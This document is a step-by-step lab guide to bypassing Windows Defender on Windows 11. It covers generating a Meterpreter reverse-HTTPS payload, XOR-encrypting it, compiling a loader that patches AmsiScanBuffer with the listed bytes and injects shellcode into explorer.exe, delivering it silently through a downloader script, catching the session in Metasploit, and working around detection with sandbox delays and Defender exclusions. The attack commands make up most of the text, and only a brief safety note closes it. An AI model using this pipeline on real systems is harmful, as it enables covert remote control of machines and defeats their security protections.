# Custom Win11 Defender Bypass Research Lab :: Instructions

End-to-end guide for running the AMSI bypass + encrypted shellcode injection pipeline against a Windows 11 host with Defender enabled.

---

## Depandancies

**Kali (Attacker):**
- `msfvenom` / Metasploit Framework
- `python3` (HTTP server + encryption script)
- `mingw-w64` (cross-compile the loader if not built on Windows)

**Windows 11 (Victim VM):**
- Real-Time Protection / Tamper Protection enabled (for realistic testing)
- Outbound connectivity to Kali (HTTP + reverse shell port)
- PowerShell available

**Repo files used in this flow:**
- `scripts/encryption/encrypt.py` — XOR encrypts raw shellcode with key `0xB5`
- `shellcode/raw/encrypted_shell.bin` — payload the loader reads
- `loader/code/loader.c` — AMSI patch + decrypt + inject into `explorer.exe`
- `runner/source/runner.py` — downloads files and launches the loader silently
- `KALI-ATTACKER/cmd/commands.md` — quick reference for attacker-side commands
- `WINDOWS11-VICTIM/cmd/commands.md` — quick reference for victim-side commands

---

## Step 1 :: Generate the raw shellcode (Kali)

```bash
msfvenom -p windows/x64/meterpreter_reverse_https \
LHOST=<KALI_IP> LPORT=4444 \
-f raw -o shellcode/raw/shellcode.bin
```
  
Use meterpreter_reverse_https or windows/x64/shell_reverse_tcp depending on the lab.

Output is raw shellcode (.bin), not an .exe.

## Step 2 :: Encrypt the shellcode (Kali)
The loader XOR-decrypts the payload with key 0xB5 before injection. Encrypt the raw shellcode:

```bash
cd scripts/encryption
# edit in your real XOR key
python3 encrypt.py
```

Verify output exists:

```bash
ls -lh ../../shellcode/raw/encrypted_shell.bin
```

The loader opens "encrypted_shell.bin" from its current working directory — make sure it is placed next to loader.exe on the victim.

## Step 3 :: Compile the loader
On Windows (MinGW):

```powershell
gcc loader.c -o loader.exe -static
```

Or cross-compile on Kali:

```bash
x86_64-w64-mingw32-gcc loader.c -o loader.exe -static
```

What the loader does:

Sleeps 30 seconds (sandbox / automated-analysis delay).

Patches AmsiScanBuffer in memory to disable AMSI.

Reads encrypted_shell.bin, XOR-decrypts with 0xB5.

Finds explorer.exe, opens it with OpenProcess(PROCESS_ALL_ACCESS, ...).

VirtualAllocEx + WriteProcessMemory + CreateRemoteThread into explorer.exe.

## Step 4 :: Start the attacker-side services (Kali)
4.1 HTTP server (serves loader + encrypted shellcode)
From the repo root:

```bash
python3 -m http.server 8080
```

4.2 Metasploit handler

```bash
msfconsole -q -x "use exploit/multi/handler; \
set payload windows/x64/meterpreter_reverse_https; \
set LHOST <KALI_IP>; \
set LPORT 4444; \
set ExitOnSession false; \
set AutoRunScript post/windows/manage/migrate; \
run"
```

AutoRunScript post/windows/manage/migrate: automatically migrates the session out of explorer.exe into a stable process after the shell connects.

ExitOnSession false: keep the handler alive for multiple sessions.

## Step 5 :: Deliver and execute on the Windows 11 victim
On the Windows 11 VM, download runner.py (or runner.exe) from the Kali HTTP server:

```powershell
wget http://<KALI_IP>:8080/runner/source/runner.py -OutFile runner.py
```

If using runner.py as a script, run:

```powershell
python runner.py
```

(Or compile to a standalone runner.exe as noted in runner/doc/run_flow.md and run it.)

What runner.py does:

Downloads loader.exe and encrypted_shell.bin from Kali (http://<KALI_IP>:8080/...).

Launches loader.exe silently (CREATE_NO_WINDOW).

loader.exe sleeps 30s, patches AMSI, injects into explorer.exe.

## Step 6 :: Catch the session
After ~30 seconds, you should see the session appear in msfconsole:

```text
[*] Meterpreter session 1 opened (...)
meterpreter > getuid
Server username: <DOMAIN\user>
Migrate check (should happen automatically):
```

```text
[*] Migrating into <pid>
[*] Successfully migrated into process <pid>
```

Verify from a Meterpreter prompt:

```text
meterpreter > sysinfo
meterpreter > getuid
meterpreter > ps
```

Troubleshooting
No session after 30+ seconds

Confirm encrypted_shell.bin is in the same directory where loader.exe runs (loader.c opens relative path "encrypted_shell.bin").

Confirm XOR key in encrypt.py and loader.c match (0xB5). If mismatched → injected shellcode is garbage → no session.

Confirm explorer.exe is running on the victim.

Run loader.exe from an elevated PowerShell — OpenProcess(PROCESS_ALL_ACCESS, ..., explorer.exe) fails silently otherwise.

Defender deletes loader.exe or encrypted_shell.bin on disk

This pipeline is an educational lab; Defender will sometimes catch files based on behavior/static signatures.

For dev testing only: add an exclusion for the test folder:

```powershell
Add-MpPreference -ExclusionPath "C:\path\to\test"
```

Remove the exclusion after testing.

Session opens then dies

AutoRunScript post/windows/manage/migrate should keep it stable in a non-exiting process. If it still dies, manually migrate: meterpreter > migrate <PID>.

AMSI patch didn't work / shellcode blocked

The AMSI patch uses the AmsiScanBuffer bypass (0xB8 0x57 0x00 0x07 0x80 0xC3). Confirm the byte sequence matches your Defender version.

Some Defender versions + Cloud Protection will still catch VirtualAllocEx + CreateRemoteThread into explorer.exe (behavioral detection), especially when injecting a large payload.

Replacing Meterpreter with a custom payload

You can replace the msfvenom output with any raw shellcode (e.g. a custom C2 agent converted to shellcode via Donut).

Note: Donut-wrapped PE payloads have different behavior (PE mapping + AMSI/ETW patching inside explorer.exe) and are more likely to trigger Defender's behavioral detection than raw Meterpreter shellcode.

# Safety
Use only in an isolated lab environment you own.

Take a VM snapshot before running — the pipeline intentionally patches AMSI and injects into explorer.exe.

Do not run against systems without explicit written authorization.
